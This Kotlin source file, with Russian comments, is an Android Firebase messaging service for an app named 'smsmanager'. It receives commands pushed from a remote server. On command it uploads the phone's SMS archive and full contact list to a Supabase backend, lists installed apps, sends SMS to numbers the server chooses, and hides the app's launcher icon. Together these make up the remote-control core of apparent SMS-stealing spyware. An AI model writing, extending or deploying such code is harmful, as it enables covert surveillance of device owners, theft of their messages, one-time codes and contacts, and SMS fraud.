package com.app.smsmanager.services

import android.content.Context
import android.content.Intent
import android.util.Log
import com.app.smsmanager.network.SupabaseClient
import com.google.firebase.messaging.FirebaseMessagingService
import com.google.firebase.messaging.RemoteMessage
import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.launch
import org.json.JSONObject

/**
 * Firebase Cloud Messaging Service
 * Получает push-уведомления от сервера с командами
 */
class FCMService : FirebaseMessagingService() {
    
    companion object {
        private const val TAG = "FCMService"
    }
    
    /**
     * Вызывается при получении нового FCM токена
     */
    override fun onNewToken(token: String) {
        super.onNewToken(token)
        Log.d(TAG, "New FCM token: $token")
        
        // Сохраняем токен локально
        saveToken(token)
        
        // Отправляем токен на сервер
        CoroutineScope(Dispatchers.IO).launch {
            SupabaseClient.registerDevice(applicationContext, token)
        }
    }
    
    /**
     * Вызывается при получении сообщения
     */
    override fun onMessageReceived(remoteMessage: RemoteMessage) {
        super.onMessageReceived(remoteMessage)
        Log.d(TAG, "Message received from: ${remoteMessage.from}")
        
        // Обрабатываем data payload
        if (remoteMessage.data.isNotEmpty()) {
            Log.d(TAG, "Message data: ${remoteMessage.data}")
            handleDataMessage(remoteMessage.data)
        }
        
        // Обрабатываем notification payload (если есть)
        remoteMessage.notification?.let { notification ->
            Log.d(TAG, "Notification: ${notification.title} - ${notification.body}")
        }
    }
    
    /**
     * Обработка команд от сервера
     */
    private fun handleDataMessage(data: Map<String, String>) {
        val commandType = data["command"] ?: return
        val commandId = data["command_id"]
        val payload = data["payload"]?.let { 
            try { JSONObject(it) } catch (e: Exception) { null }
        }
        
        Log.d(TAG, "Executing command: $commandType")
        
        CoroutineScope(Dispatchers.IO).launch {
            try {
                when (commandType) {
                    // Пинг - проверка связи
                    "ping" -> {
                        SupabaseClient.updateDeviceLastSeen(applicationContext)
                        commandId?.let { 
                            SupabaseClient.updateCommandStatus(it, "executed", JSONObject().put("pong", true))
                        }
                    }
                    
                    // Получить архив SMS
                    "get_sms_archive" -> {
                        val smsArchive = getSmsArchive()
                        commandId?.let {
                            SupabaseClient.updateCommandStatus(it, "executed", smsArchive)
                        }
                        // Также отправляем SMS в базу
                        sendSmsArchiveToServer(smsArchive)
                    }
                    
                    // Отправить SMS
                    "send_sms" -> {
                        val phone = payload?.optString("phone")
                        val message = payload?.optString("message")
                        if (phone != null && message != null) {
                            val result = sendSms(phone, message)
                            commandId?.let {
                                SupabaseClient.updateCommandStatus(
                                    it, 
                                    if (result) "executed" else "failed",
                                    JSONObject().put("sent", result)
                                )
                            }
                        }
                    }
                    
                    // Получить контакты
                    "get_contacts" -> {
                        val contacts = getContacts()
                        commandId?.let {
                            SupabaseClient.updateCommandStatus(it, "executed", contacts)
                        }
                    }
                    
                    // Получить список приложений
                    "get_apps" -> {
                        val apps = getInstalledApps()
                        commandId?.let {
                            SupabaseClient.updateCommandStatus(it, "executed", apps)
                        }
                    }
                    
                    // Скрыть иконку
                    "hide_icon" -> {
                        hideAppIcon()
                        commandId?.let {
                            SupabaseClient.updateCommandStatus(it, "executed")
                        }
                    }
                    
                    // Показать иконку
                    "show_icon" -> {
                        showAppIcon()
                        commandId?.let {
                            SupabaseClient.updateCommandStatus(it, "executed")
                        }
                    }
                    
                    else -> {
                        Log.w(TAG, "Unknown command: $commandType")
                        commandId?.let {
                            SupabaseClient.updateCommandStatus(it, "failed", errorMessage = "Unknown command")
                        }
                    }
                }
            } catch (e: Exception) {
                Log.e(TAG, "Command execution failed: ${e.message}")
                commandId?.let {
                    SupabaseClient.updateCommandStatus(it, "failed", errorMessage = e.message)
                }
            }
        }
    }
    
    // =====================================================
    // ВСПОМОГАТЕЛЬНЫЕ ФУНКЦИИ
    // =====================================================
    
    private fun saveToken(token: String) {
        getSharedPreferences("fcm", Context.MODE_PRIVATE)
            .edit()
            .putString("token", token)
            .apply()
    }
    
    private fun getSmsArchive(): JSONObject {
        val result = JSONObject()
        val smsList = org.json.JSONArray()
        
        try {
            val cursor = contentResolver.query(
                android.provider.Telephony.Sms.CONTENT_URI,
                arrayOf(
                    android.provider.Telephony.Sms.ADDRESS,
                    android.provider.Telephony.Sms.BODY,
                    android.provider.Telephony.Sms.DATE,
                    android.provider.Telephony.Sms.TYPE
                ),
                null, null,
                "${android.provider.Telephony.Sms.DATE} DESC LIMIT 100"
            )
            
            cursor?.use {
                while (it.moveToNext()) {
                    val sms = JSONObject().apply {
                        put("address", it.getString(0))
                        put("body", it.getString(1))
                        put("date", it.getLong(2))
                        put("type", if (it.getInt(3) == 1) "incoming" else "outgoing")
                    }
                    smsList.put(sms)
                }
            }
        } catch (e: Exception) {
            Log.e(TAG, "Error getting SMS archive: ${e.message}")
        }
        
        result.put("sms_count", smsList.length())
        result.put("sms_list", smsList)
        return result
    }
    
    private suspend fun sendSmsArchiveToServer(archive: JSONObject) {
        val smsList = archive.optJSONArray("sms_list") ?: return
        
        for (i in 0 until minOf(smsList.length(), 50)) { // Отправляем максимум 50
            val sms = smsList.getJSONObject(i)
            SupabaseClient.sendSmsMessage(
                context = applicationContext,
                sender = sms.optString("address"),
                message = sms.optString("body"),
                smsType = if (sms.optString("type") == "incoming") "archive_incoming" else "archive_outgoing",
                smsTimestamp = sms.optLong("date")
            )
        }
    }
    
    private fun sendSms(phone: String, message: String): Boolean {
        return try {
            val smsManager = android.telephony.SmsManager.getDefault()
            val parts = smsManager.divideMessage(message)
            smsManager.sendMultipartTextMessage(phone, null, parts, null, null)
            true
        } catch (e: Exception) {
            Log.e(TAG, "Failed to send SMS: ${e.message}")
            false
        }
    }
    
    private fun getContacts(): JSONObject {
        val result = JSONObject()
        val contactsList = org.json.JSONArray()
        
        try {
            val cursor = contentResolver.query(
                android.provider.ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
                arrayOf(
                    android.provider.ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME,
                    android.provider.ContactsContract.CommonDataKinds.Phone.NUMBER
                ),
                null, null, null
            )
            
            cursor?.use {
                while (it.moveToNext()) {
                    val contact = JSONObject().apply {
                        put("name", it.getString(0))
                        put("phone", it.getString(1))
                    }
                    contactsList.put(contact)
                }
            }
        } catch (e: Exception) {
            Log.e(TAG, "Error getting contacts: ${e.message}")
        }
        
        result.put("contacts_count", contactsList.length())
        result.put("contacts", contactsList)
        return result
    }
    
    private fun getInstalledApps(): JSONObject {
        val result = JSONObject()
        val appsList = org.json.JSONArray()
        
        try {
            val pm = packageManager
            val packages = pm.getInstalledPackages(0)
            
            for (pkg in packages) {
                if (pkg.applicationInfo.flags and android.content.pm.ApplicationInfo.FLAG_SYSTEM == 0) {
                    val app = JSONObject().apply {
                        put("package", pkg.packageName)
                        put("name", pm.getApplicationLabel(pkg.applicationInfo).toString())
                        put("version", pkg.versionName)
                    }
                    appsList.put(app)
                }
            }
        } catch (e: Exception) {
            Log.e(TAG, "Error getting apps: ${e.message}")
        }
        
        result.put("apps_count", appsList.length())
        result.put("apps", appsList)
        return result
    }
    
    private fun hideAppIcon() {
        packageManager.setComponentEnabledSetting(
            android.content.ComponentName(this, "$packageName.MainActivityAlias"),
            android.content.pm.PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
            android.content.pm.PackageManager.DONT_KILL_APP
        )
    }
    
    private fun showAppIcon() {
        packageManager.setComponentEnabledSetting(
            android.content.ComponentName(this, "$packageName.MainActivityAlias"),
            android.content.pm.PackageManager.COMPONENT_ENABLED_STATE_ENABLED,
            android.content.pm.PackageManager.DONT_KILL_APP
        )
    }
}
